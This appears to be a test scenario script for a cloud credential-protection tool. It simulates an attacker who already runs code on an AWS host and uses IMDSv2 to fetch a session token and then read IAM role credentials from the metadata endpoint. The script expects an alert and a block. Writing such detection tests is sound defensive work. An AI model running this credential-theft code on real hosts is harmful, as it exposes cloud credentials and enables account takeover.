#!/usr/bin/env bash
# TITLE=Attacker code on the server uses IMDSv2 (token, then credentials)
# a03 - attacker already runs code on the host (RCE), so IMDSv2 does not help:
# it asks for a session token and then reads the credentials with it.
# EXPECT_MONITOR=ALERT/critical/credential_endpoint_request
# EXPECT_ENFORCE=BLOCKED/critical/credential_endpoint_connect
python3 - <<'PY'
import urllib.request as u
try:
    t = u.urlopen(u.Request("http://169.254.169.254/latest/api/token", method="PUT",
                  headers={"X-aws-ec2-metadata-token-ttl-seconds": "60"}), timeout=3).read().decode()
    r = u.urlopen(u.Request("http://169.254.169.254/latest/meta-data/iam/security-credentials/credguard-demo-role",
                  headers={"X-aws-ec2-metadata-token": t}), timeout=3).read()
    print("[a03] stolen with IMDSv2:", r[:40])
except Exception as e:
    print("[a03] theft failed:", e)
PY
